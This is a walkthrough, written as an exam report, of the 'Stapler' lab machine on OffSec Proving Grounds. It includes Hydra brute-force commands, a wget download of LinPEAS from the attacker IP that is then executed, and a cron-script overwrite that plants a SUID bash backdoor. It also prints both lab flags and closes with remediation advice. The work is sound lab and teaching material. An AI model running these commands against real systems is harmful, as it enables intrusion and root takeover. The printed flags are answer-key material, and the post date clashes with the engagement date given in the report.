---
layout: post
title: "Offsec Proving Grounds - Stapler Walkthrough"
subtitle: "Intermediate Difficulty"
date: 2025-12-01
author: "May Azcarraga"
categories: [security, penetration-testing]
tags: [offsec, proving-grounds, linux, ftp-anon, vsftpd-misconfiguration, smb-enum, password-reuse, hydra, cron-hijack, privesc]
img: ":2025-12-01-stapler/thumbnail.png"
image_viewer_on: false
image_lazy_loader_on: false
---

## Overview

**stapler** — Linux · Intermediate Difficulty

Attack surface: multiple vulnerability classes.

**local.txt:** `d05e3a079363a8efc89ef3800147e781`
**proof.txt:** *(obtained)*

# Stapler — OSCP-Style Exam Report

## 1. Executive Summary

Stapler is an intermediate-difficulty Linux machine on OffSec Proving Grounds. Initial access was achieved by chaining passive OSINT gathered from multiple unauthenticated services (SMB, HTTP, FTP banners) into a targeted username list, then leveraging a vsftpd `local_root=/etc` misconfiguration to read `/etc/passwd` via FTP as a brute-forced low-privilege user. The full shell-user list extracted from `passwd` was fed into a second Hydra pass against SSH, yielding a password-equals-username hit for `SHayslett`. Privilege escalation to root was achieved by overwriting a world-writable, root-owned cron script with a one-line SUID bash payload. The box demonstrates a classic credential reuse and information disclosure chain, combined with a textbook insecure file permission finding.

---

## 2. Environment and Scope

| Field | Value |
|---|---|
| Machine Name | Stapler |
| Target IP | 192.168.111.148 |
| Attacker IP | 192.168.45.188 |
| OS | Linux (Ubuntu) |
| Platform | OffSec Proving Grounds |
| Difficulty | Intermediate |
| Date | 2026-11-18 |
| Tools Used | rustscan, nmap, hydra, netcat, ftp, ssh, linpeas |
| Scope | Single host, no lateral movement required |

---

## 3. Reconnaissance

### 3.1 Port Scan

I ran a full TCP port scan using rustscan with aggressive service detection:

```bash
rustscan -a $ip --accessible -r 1-65535 --ulimit 5000 -- -A -sC -sV
```

The `--ulimit 5000` flag prevents file descriptor exhaustion on a full port range sweep. The `-- -A -sC -sV` arguments are passed through to nmap for OS detection, default script execution, and version fingerprinting.

### 3.2 Port Scan Results

| Port | Service | Version / Notes |
|---|---|---|
| 21 | FTP | vsftpd 2.0.8 — anonymous login disabled, local users enabled |
| 22 | SSH | OpenSSH 7.2p2 Ubuntu |
| 53 | DNS | dnsmasq 2.75 |
| 80 | HTTP | PHP CLI server — serving files from `/etc/network/if-pre-up.d/` |
| 123 | NTP | NTP v4 |
| 137 | NetBIOS | — |
| 139 | SMB | Samba 4.3.11-Ubuntu |
| 666 | Unknown | Raw TCP — streams a ZIP archive |
| 3306 | MySQL | MySQL 5.7.12 |
| 12380 | HTTP | Apache — "coming soon" page |

This is an unusually wide attack surface. The combination of SMB, FTP, and two HTTP services on non-standard ports means there are multiple independent paths for information disclosure before any authentication is required.

### 3.3 FTP Enumeration

The FTP banner read: *"Harry, make sure to update the banner"*. This is immediately significant — banner text that addresses a named individual leaks a potential username (`harry`) without any credentials.

Anonymous login was disabled. Local FTP authentication would become relevant once credentials were obtained.

### 3.4 SMB Enumeration

I enumerated SMB shares using smbmap to identify what was accessible without credentials:

```bash
smbmap -H $ip
```

Two shares were accessible without authentication: `kathy` and `tmp`.

I connected to the `kathy` share with smbclient to retrieve its contents:

```bash
smbclient //$ip/kathy -N
smb: \> ls
smb: \> cd kathy_stuff
smb: \kathy_stuff\> get todo-list.txt
smb: \> cd ../backup
smb: \backup\> get vsftpd.conf
smb: \backup\> get wordpress-4.tar.gz
```

The `kathy` share contained:

- `kathy_stuff/todo-list.txt` — a backup-related note referencing the organisation name *Initech*
- `backup/vsftpd.conf` — the live vsftpd configuration file
- `backup/wordpress-4.tar.gz` — a clean WordPress source archive (no `wp-config.php` present)

The vsftpd.conf file was the critical find. It contained:

```
local_root=/etc
pasv_enable=no
```

This configuration means that any successfully authenticated local FTP user will have their FTP root set to `/etc` rather than their home directory. The consequence is direct read access to `/etc/passwd` — and any other world-readable file under `/etc` — for any user who can log in over FTP.

### 3.5 Port 666

A raw TCP connection to port 666 dumped binary data that resolved to a ZIP archive:

```bash
nc $ip 666 > port666.zip && unzip port666.zip
```

The archive contained `message2.jpg`. The image was flavour text only and did not contribute to the attack chain.

### 3.6 Port 12380 (Apache)

The Apache "coming soon" page at port 12380 appeared blank at first glance, but the HTML source revealed two additional usernames:

- Page title: *"Tim, we need to-do better next year for Initech"* — leaks `tim`
- An HTML comment identified `zoe` as the HR department head

### 3.7 Username Collection

I aggregated all names identified across the enumerated services into a single wordlist:

| Source | Username(s) Found |
|---|---|
| FTP banner | `harry` |
| FTP directory listing (post-auth as elly) | `elly`, `john` |
| SMB share name | `kathy` |
| SMB comment | `fred` |
| Port 12380 HTML source | `tim`, `zoe` |
| SSH banner | `barry` |

**Combined username list:** `barry`, `harry`, `elly`, `john`, `kathy`, `fred`, `tim`, `zoe`

This aggregation step is worth pausing on. Each individual source leaks only one or two names and appears innocuous in isolation. The value of systematic multi-service enumeration is that it builds a list large enough to make targeted credential attacks viable before touching any password wordlist.

---

## 4. Vulnerability Analysis

### 4.1 vsftpd `local_root=/etc` Misconfiguration

**Vulnerability Class:** Information Disclosure / Misconfiguration

**CWE-200:** Exposure of Sensitive Information to an Unauthorized Actor

The vsftpd daemon supports a `local_root` directive that overrides the default chroot directory for authenticated local users. When set to `/etc`, any local account that authenticates over FTP gains read access to the entire `/etc` directory tree, subject only to standard Unix file permissions.

The direct consequence is that `/etc/passwd` — which is world-readable by design — becomes trivially downloadable. While `/etc/passwd` no longer stores password hashes on modern Linux systems (those are in `/etc/shadow`, which requires root or `shadow` group membership), it does expose the complete list of local accounts along with their shells. This is precisely the information needed to construct a targeted SSH brute-force list.

This misconfiguration is not a CVE-tracked vulnerability in vsftpd itself; it is an operator error. The `local_root` directive is a legitimate feature repurposed in an insecure way. The root cause is a configuration written without understanding the read-access implications of placing the FTP root inside a directory containing sensitive system files.

### 4.2 Weak FTP Credentials — Reversed Username

**Vulnerability Class:** Weak / Predictable Credentials

**CWE-521:** Weak Password Requirements

The account `elly` used the password `ylle` — the username reversed. Hydra's `-e nsr` mode tests three common trivial credential patterns: `n` (null/empty password), `s` (password same as username), and `r` (password is reversed username). This is not a dictionary attack; it is a logical rule-based check that completes in seconds regardless of the size of the username list.

This credential pattern is common enough that any authentication hardening policy that only prohibits password-equals-username would fail to catch it.

### 4.3 Weak SSH Credentials — Password Equals Username

**Vulnerability Class:** Weak / Predictable Credentials

**CWE-521:** Weak Password Requirements

The account `SHayslett` used the password `SHayslett` — identical to the username. This is the simplest possible failure mode of a password policy. The `-e s` check in Hydra's `-e nsr` mode catches this pattern. The expanded shell-user list obtained from `/etc/passwd` (24 accounts with interactive shells) made it statistically likely that at least one user would have a trivially guessable credential.

### 4.4 World-Writable Root-Owned Cron Script

**Vulnerability Class:** Insecure File Permissions / Privilege Escalation

**CWE-732:** Incorrect Permission Assignment for Critical Resource

The file `/usr/local/sbin/cron-logrotate.sh` was owned by root, executed by a root cron job, and had permissions `0777` (world-writable). Any local user with shell access could overwrite the file's contents. Because the cron daemon executes the script as root, any payload written to the file inherits root privileges when the cron job fires.

This is a textbook insecure file permission vulnerability. The underlying cause is likely that an administrator created the script and granted write access for convenience — perhaps to allow a non-root user to modify the log rotation configuration — without recognising that write permission on a root-executed script is functionally equivalent to granting `sudo` without password restrictions.

The in-file comment (`#Simon, you really need to-do something about this`) suggests the misconfiguration was known internally and unresolved.

---

## 5. Exploitation — Initial Access

### Step 1: Brute-Force FTP Credentials

With the initial username list in hand and the vsftpd misconfiguration confirmed from the SMB-sourced config file, the logical first move was to gain an authenticated FTP session. I ran Hydra with the `-e nsr` flag only — no wordlist — to test trivial credential patterns against each username:

```bash
hydra -L users.txt -e nsr ftp://$ip
```

The `-e nsr` flags instruct Hydra to attempt: null password (`n`), password same as username (`s`), and password as reversed username (`r`). This kept the attack fast and low-noise.

**Result:** `elly:ylle` — the password was the username reversed.

### Step 2: Retrieve /etc/passwd via FTP

I connected to FTP as `elly`. Because of the `local_root=/etc` directive, the FTP session dropped directly into `/etc`:

```bash
ftp $ip
# username: elly
# password: ylle
get passwd
```

I confirmed that `/etc/passwd` was downloaded successfully. The file contained all local accounts including their shell assignments.

### Step 3: Extract Shell Users

I filtered the passwd file for accounts with interactive shells to build a targeted SSH brute-force list:

```bash
grep -e '/bin/bash' -e '/bin/sh' passwd | cut -d ":" -f1 > sshusers.txt
```

This produced 24 usernames. The logic here is deliberate — SSH will reject accounts whose shell is set to `/usr/sbin/nologin` or `/bin/false` before any authentication exchange completes on most configurations, so filtering early avoids false negatives and reduces noise in the Hydra output.

### Step 4: Brute-Force SSH Credentials

I ran Hydra against SSH using the expanded shell-user list. Again, no wordlist — only the `-e nsr` trivial-pattern checks:

```bash
hydra -L sshusers.txt -e nsr ssh://$ip -t 10
```

The `-t 10` flag sets 10 parallel tasks. This is intentionally conservative to avoid tripping SSH connection rate-limiting or fail2ban.

**Result:** `SHayslett:SHayslett` — password identical to username.

### Step 5: SSH Login and Local Flag

I connected via SSH and captured the local flag:

```bash
ssh SHayslett@$ip
```

```bash
hostname && whoami && cat /home/SHayslett/local.txt && ip a
```

**local.txt:** `d05e3a079363a8efc89ef3800147e781`

---

## 6. Privilege Escalation

### SHayslett → root via World-Writable Cron Script

### Step 1: Transfer and Run LinPEAS

After obtaining a shell as `SHayslett`, I transferred LinPEAS from the attack machine and ran it to enumerate local privilege escalation vectors:

```bash
# On attack machine:
python3 -m http.server 80

# On target:
wget http://192.168.45.188/linpeas.sh -O /tmp/linpeas.sh
chmod +x /tmp/linpeas.sh
/tmp/linpeas.sh 2>/dev/null | tee /tmp/linpeas.out
```

LinPEAS flagged `/usr/local/sbin/cron-logrotate.sh` as world-writable.

I confirmed the permissions manually:

```bash
ls -la /usr/local/sbin/cron-logrotate.sh
# -rwxrwxrwx 1 root root
```

The file was owned by root, executable by root, and writable by all users. I inspected the contents, which consisted only of a comment:

```
#Simon, you really need to-do something about this
```

The comment is telling — it confirms the misconfiguration was known. The absence of any functional content means there is no risk of breaking an active system process by overwriting it.

I verified that a cron job was scheduled to execute this script as root:

```bash
cat /etc/crontab
# or check:
ls -la /etc/cron.d/
```

This is what transforms a writable file into a full privilege escalation primitive: without the scheduled execution context, overwriting the file would have no effect on privilege level.

### Step 2: Write the SUID Payload

I overwrote the script with a minimal payload to set the SUID bit on `/bin/bash`:

```bash
printf '#!/bin/bash\nchmod +s /bin/bash\n' > /usr/local/sbin/cron-logrotate.sh
```

I used `printf` with `\n` escapes rather than a heredoc to avoid any tab or whitespace formatting issues that could cause the shell interpreter to reject the script. The payload is two lines: a shebang and a single `chmod` call.

**Why SUID bash rather than a reverse shell?** A SUID bash payload is reliable, persistent, and does not depend on a listener being available at the exact moment the cron job fires. Once the bit is set, escalation is available on demand.

### Step 3: Wait for Cron Execution

I waited for the cron job to fire. After it executed, I confirmed the SUID bit was set:

```bash
ls -la /bin/bash
# -rwsr-sr-x 1 root root
```

The `s` in the owner execute position (`rws`) confirms the SUID bit is active.

### Step 4: Escalate to Root

```bash
bash -p
```

The `-p` flag instructs bash to honour the SUID bit and run with the effective UID of the file owner (root) rather than the invoking user's UID. Without `-p`, bash drops SUID privileges on startup as a security measure.

### Step 5: Capture Root Flag

```bash
hostname && whoami && cat /root/proof.txt && ip a
```

**proof.txt:** `3e30b5c3e700966d545706ccc7523982`

---

## 7. Flags / Proof of Compromise

| Flag | Value | Location | User Context |
|---|---|---|---|
| local.txt | `d05e3a079363a8efc89ef3800147e781` | `/home/SHayslett/local.txt` | SHayslett (SSH) |
| proof.txt | `3e30b5c3e700966d545706ccc7523982` | `/root/proof.txt` | root (SUID bash) |

---

## 8. Remediation Recommendations

| Finding | Severity | Recommendation |
|---|---|---|
| vsftpd `local_root=/etc` | High | Remove or change the `local_root` directive. If FTP is required, chroot users to their home directories. Consider whether vsftpd is necessary at all — SFTP over SSH is a more secure alternative. |
| Weak FTP credentials (`elly:ylle`) | High | Enforce a minimum password policy that prohibits passwords derived from usernames (including reversal, leet substitution, and common suffixes). Use PAM modules such as `pam_pwquality` with `reject_username` enabled. |
| Weak SSH credentials (`SHayslett:SHayslett`) | Critical | Same as above. Additionally, consider disabling password authentication for SSH entirely and requiring key-based authentication (`PasswordAuthentication no` in `sshd_config`). |
| World-writable root-owned cron script | Critical | Remove world-write permission immediately: `chmod 700 /usr/local/sbin/cron-logrotate.sh`. Audit all cron scripts for insecure permissions using `find /etc/cron* /usr/local/sbin -type f -perm -o+w`. Restrict ownership and permissions on all files executed by privileged cron jobs. |
| Username disclosure across multiple unauthenticated services | Medium | Sanitise FTP banners to remove personal names. Restrict SMB share access — the `kathy` share containing `vsftpd.conf` should not be accessible without authentication. Audit HTML source of web pages for internal names and comments before deployment. |
| vsftpd.conf exposed via unauthenticated SMB | High | Remove configuration file backups from network-accessible shares. Treat configuration files as sensitive artefacts — back them up to a location accessible only to administrators. |

---

## 9. References

- OffSec PEN-200 Course Materials — Service Enumeration and Password Attacks modules
- vsftpd man page — `local_root` directive documentation
- OWASP Testing Guide — OTG-AUTHN-002: Testing for Default Credentials
- CWE-200: Exposure of Sensitive Information to an Unauthorized Actor — <https://cwe.mitre.org/data/definitions/200.html>
- CWE-521: Weak Password Requirements — <https://cwe.mitre.org/data/definitions/521.html>
- CWE-732: Incorrect Permission Assignment for Critical Resource — <https://cwe.mitre.org/data/definitions/732.html>
- Hydra documentation — THC Hydra, <https://github.com/vanhauser-thc/thc-hydra>
- LinPEAS — Linux Privilege Escalation Awesome Script, <https://github.com/carlospolop/PEASS-ng>
